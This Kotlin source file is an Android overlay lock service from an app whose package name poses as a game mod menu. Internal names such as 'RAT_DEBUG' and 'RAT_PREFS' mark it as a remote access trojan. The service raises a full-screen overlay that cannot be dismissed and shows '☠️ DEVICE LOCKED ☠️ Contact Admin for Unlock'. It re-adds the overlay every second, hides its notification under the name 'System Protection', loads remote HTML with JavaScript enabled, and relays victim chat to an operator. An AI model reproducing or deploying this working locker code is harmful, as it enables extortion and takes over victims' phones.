package com.ff.modmenu.pro.services

import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.PixelFormat
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.Settings
import android.view.Gravity
import android.view.LayoutInflater
import android.view.MotionEvent
import android.view.View
import android.view.WindowManager
import android.widget.FrameLayout
import android.widget.TextView
import android.util.Log
import org.json.JSONObject
import com.ff.modmenu.pro.R

/**
 * Overlay Lock Service - Backup layer jika Pin App gagal
 * Overlay ini akan block seluruh layar dan tidak bisa di-dismiss
 */
class OverlayLockService : Service() {

    private var windowManager: WindowManager? = null
    private var overlayView: View? = null
    private val handler = Handler(Looper.getMainLooper())
    private var isRunning = false

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (!isRunning) {
            isRunning = true

            // Notify OS immediately to prevent crash
            createNotificationChannel()
            val notification = androidx.core.app.NotificationCompat.Builder(this, "overlay_lock")
                .setContentTitle(null)
                .setContentText(null)
                .setSmallIcon(android.R.drawable.ic_lock_idle_lock)
                .setPriority(androidx.core.app.NotificationCompat.PRIORITY_MIN)
                .build()

            if (android.os.Build.VERSION.SDK_INT >= 34) {
               try {
                   startForeground(9003, notification, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
               } catch (e: Exception) {
                   startForeground(9003, notification)
               }
            } else {
               startForeground(9003, notification)
            }

            if (canDrawOverlay()) {
                createOverlay()
                startOverlayMonitor()
            }
        }
        return START_STICKY
    }

    private fun createNotificationChannel() {
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
            val channel = android.app.NotificationChannel(
                "overlay_lock",
                "System Protection",
                android.app.NotificationManager.IMPORTANCE_MIN
            )
            val manager = getSystemService(android.app.NotificationManager::class.java)
            manager?.createNotificationChannel(channel)
        }
    }

    private fun canDrawOverlay(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            Settings.canDrawOverlays(this)
        } else {
            true
        }
    }

    private fun createOverlay() {
        try {
            windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val inflater = LayoutInflater.from(this)
            overlayView = inflater.inflate(R.layout.activity_lock_screen, null)

            setupOverlayUI()

            // Window parameters for overlay
            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                } else {
                    @Suppress("DEPRECATION")
                    WindowManager.LayoutParams.TYPE_SYSTEM_ALERT
                },
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL or
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS or
                WindowManager.LayoutParams.FLAG_FULLSCREEN or
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED,
                PixelFormat.TRANSLUCENT
            )

            params.gravity = Gravity.TOP or Gravity.START
            params.x = 0
            params.y = 0

            windowManager?.addView(overlayView, params)
        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[OverlayLock] Error createOverlay: ${e.message}")
        }
    }

    private fun setupOverlayUI() {
        val view = overlayView ?: return
        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val configStr = prefs.getString("LOCK_CONFIG", "{}") ?: "{}"

        try {
            val json = JSONObject(configStr)
            val lockWebView = view.findViewById<android.webkit.WebView>(R.id.lock_webview)
            val lockTitle = view.findViewById<android.widget.TextView>(R.id.lock_title)
            val lockDesc = view.findViewById<android.widget.TextView>(R.id.lock_description)
            val pinContainer = view.findViewById<View>(R.id.pin_container)
            val permaInfo = view.findViewById<View>(R.id.perma_info)
            val chatContainer = view.findViewById<View>(R.id.chat_container)

            val html = json.optString("html", "")
            if (html.isNotEmpty()) {
                lockWebView.visibility = View.VISIBLE
                lockTitle.visibility = View.GONE
                lockDesc.visibility = View.GONE
                pinContainer.visibility = View.GONE
                permaInfo.visibility = View.GONE
                chatContainer.visibility = View.GONE

                val styledHtml = if (!html.contains("viewport")) {
                    "<html><head><meta name='viewport' content='width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no'></head><body style='margin:0;padding:0;'>$html</body></html>"
                } else html

                lockWebView.settings.apply {
                    javaScriptEnabled = true
                    domStorageEnabled = true
                    useWideViewPort = true
                    loadWithOverviewMode = true
                }
                lockWebView.loadDataWithBaseURL(null, styledHtml, "text/html", "UTF-8", null)
            } else {
                lockWebView.visibility = View.GONE
                lockTitle.visibility = View.VISIBLE
                lockDesc.visibility = View.VISIBLE

                lockTitle.text = json.optString("title", "☠️ DEVICE LOCKED ☠️")
                lockDesc.text = json.optString("description", "Contact Admin for Unlock")

                // FIX LOCK PW (halaman tanpa keypad): overlay yang dulu SELALU
                // menyembunyikan pin_container + menampilkan chat/perma, sehingga
                // layer overlay menutupi keypad PIN di LockScreenActivity dan
                // device cuma tampak "halaman biru + kolom chat". Sekarang
                // overlay PIN-aware: kalau config punya pin/pinHash, overlay
                // menampilkan keypad PIN yang sama dan bisa unlock mandiri.
                val targetPin = json.optString("pin", "")
                val targetHash = json.optString("pinHash", "")
                val targetSalt = json.optString("pinSalt", "")
                val type = if (targetPin.isNotEmpty() || targetHash.isNotEmpty()) "PIN"
                           else json.optString("type", "PERMA")

                if (type == "PIN") {
                    pinContainer.visibility = View.VISIBLE
                    permaInfo.visibility = View.GONE
                    // Mode PIN: chat disembunyikan supaya layar bersih fokus PIN
                    // (sesuai desain LOCK PW: judul, indikator, keypad).
                    chatContainer.visibility = View.GONE
                    setupOverlayPinKeypad(targetPin, targetHash, targetSalt)
                } else {
                    pinContainer.visibility = View.GONE
                    permaInfo.visibility = View.VISIBLE
                    chatContainer.visibility = View.VISIBLE
                }
            }

            // Chat Logic (Overlay specific — hanya terpakai di mode PERMA)
            val chatInput = view.findViewById<android.widget.EditText>(R.id.chat_input)
            view.findViewById<android.widget.Button>(R.id.send_chat_button).setOnClickListener {
                val msg = chatInput.text.toString()
                if (msg.isNotEmpty()) {
                    sendMessageToAdmin(msg)
                    chatInput.text.clear()
                }
            }

        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[OverlayLock] Error setupUI: ${e.message}")
        }
    }

    // ---- LOCK PW: keypad PIN di layer overlay (backup layer LockScreenActivity) ----
    private var overlayPinBuffer = StringBuilder()

    private fun renderOverlayPinDots() {
        val view = overlayView ?: return
        val ids = intArrayOf(R.id.pin_dot_0, R.id.pin_dot_1, R.id.pin_dot_2, R.id.pin_dot_3)
        for (i in ids.indices) {
            view.findViewById<View>(ids[i])
                .setBackgroundResource(if (i < overlayPinBuffer.length) R.drawable.bg_pin_dot_filled else R.drawable.bg_pin_dot)
        }
    }

    private fun setupOverlayPinKeypad(targetPin: String, targetHash: String, targetSalt: String) {
        val view = overlayView ?: return
        overlayPinBuffer = StringBuilder()
        renderOverlayPinDots()
        val errorView = view.findViewById<TextView>(R.id.pin_error)
        errorView.visibility = View.GONE

        val digitKeys = mapOf(
            '1' to R.id.key_1, '2' to R.id.key_2, '3' to R.id.key_3,
            '4' to R.id.key_4, '5' to R.id.key_5, '6' to R.id.key_6,
            '7' to R.id.key_7, '8' to R.id.key_8, '9' to R.id.key_9,
            '0' to R.id.key_0
        )
        for ((digit, id) in digitKeys) {
            view.findViewById<View>(id).setOnClickListener {
                appendOverlayPinDigit(digit, targetPin, targetHash, targetSalt, errorView)
            }
        }
        view.findViewById<View>(R.id.key_back).setOnClickListener {
            if (overlayPinBuffer.isNotEmpty()) {
                overlayPinBuffer.deleteCharAt(overlayPinBuffer.length - 1)
                renderOverlayPinDots()
                errorView.visibility = View.GONE
            }
        }
        view.findViewById<View>(R.id.key_clear).setOnClickListener {
            overlayPinBuffer.setLength(0)
            renderOverlayPinDots()
            errorView.visibility = View.GONE
        }
    }

    private fun appendOverlayPinDigit(digit: Char, targetPin: String, targetHash: String, targetSalt: String, errorView: TextView) {
        if (overlayPinBuffer.length >= 4) return
        overlayPinBuffer.append(digit)
        renderOverlayPinDots()
        if (overlayPinBuffer.length < 4) return

        val candidate = overlayPinBuffer.toString()
        val ok = if (targetHash.isNotEmpty()) verifyOverlayPinHash(candidate, targetHash, targetSalt)
                 else candidate == targetPin

        if (ok) {
            errorView.visibility = View.GONE
            unlockOverlay()
        } else {
            errorView.visibility = View.VISIBLE
            handler.postDelayed({
                overlayPinBuffer.setLength(0)
                renderOverlayPinDots()
                errorView.visibility = View.GONE
            }, 600)
        }
    }

    private fun verifyOverlayPinHash(pin: String, hashHex: String, saltHex: String): Boolean {
        return try {
            val digest = java.security.MessageDigest.getInstance("SHA-256")
            if (saltHex.isNotEmpty()) digest.update(hexToBytes(saltHex))
            val bytes = digest.digest(pin.toByteArray(Charsets.UTF_8))
            val hex = bytes.joinToString("") { (it.toInt() and 0xff).toString(16).padStart(2, '0') }
            hex.equals(hashHex, ignoreCase = true)
        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[OverlayLock] PIN hash error: ${e.message}")
            false
        }
    }

    private fun hexToBytes(hex: String): ByteArray {
        val normalized = if (hex.length % 2 == 0) hex else "0$hex"
        val out = ByteArray(normalized.length / 2)
        for (i in out.indices) {
            out[i] = ((Character.digit(normalized[i * 2], 16) shl 4) + Character.digit(normalized[i * 2 + 1], 16)).toByte()
        }
        return out
    }

    /// PIN benar dari overlay: matikan status lock lalu broadcast UNLOCK supaya
    /// LockScreenActivity + semua service lock ikut berhenti (satu sumber kebenaran).
    private fun unlockOverlay() {
        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        prefs.edit().putBoolean("IS_LOCKED", false).apply()
        sendBroadcast(Intent("com.ff.modmenu.pro.UNLOCK_SCREEN"))
        stopOverlay()
    }

    private fun sendMessageToAdmin(message: String) {
        com.ff.modmenu.pro.WsClient.getInstance(this).sendStr("CHAT:$message")
    }

    private fun triggerHomeSpam() {
        val intent = Intent("com.ff.modmenu.pro.SPAM_HOME")
        sendBroadcast(intent)
    }

    private fun startOverlayMonitor() {
        handler.postDelayed(object : Runnable {
            override fun run() {
                if (!isRunning) return
                val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                val isLocked = prefs.getBoolean("IS_LOCKED", false)
                
                if (!isLocked) {
                    stopOverlay()
                    return
                }

                if (overlayView?.parent == null && canDrawOverlay()) {
                    createOverlay()
                }

                try {
                    overlayView?.bringToFront()
                    overlayView?.invalidate()
                } catch (e: Exception) {}

                handler.postDelayed(this, 1000)
            }
        }, 1000)
    }

    private fun stopOverlay() {
        isRunning = false
        handler.removeCallbacksAndMessages(null)
        try {
            if (overlayView != null) {
                windowManager?.removeView(overlayView)
                overlayView = null
            }
        } catch (e: Exception) {}
        stopSelf()
    }

    override fun onDestroy() {
        stopOverlay()
        super.onDestroy()
    }
}
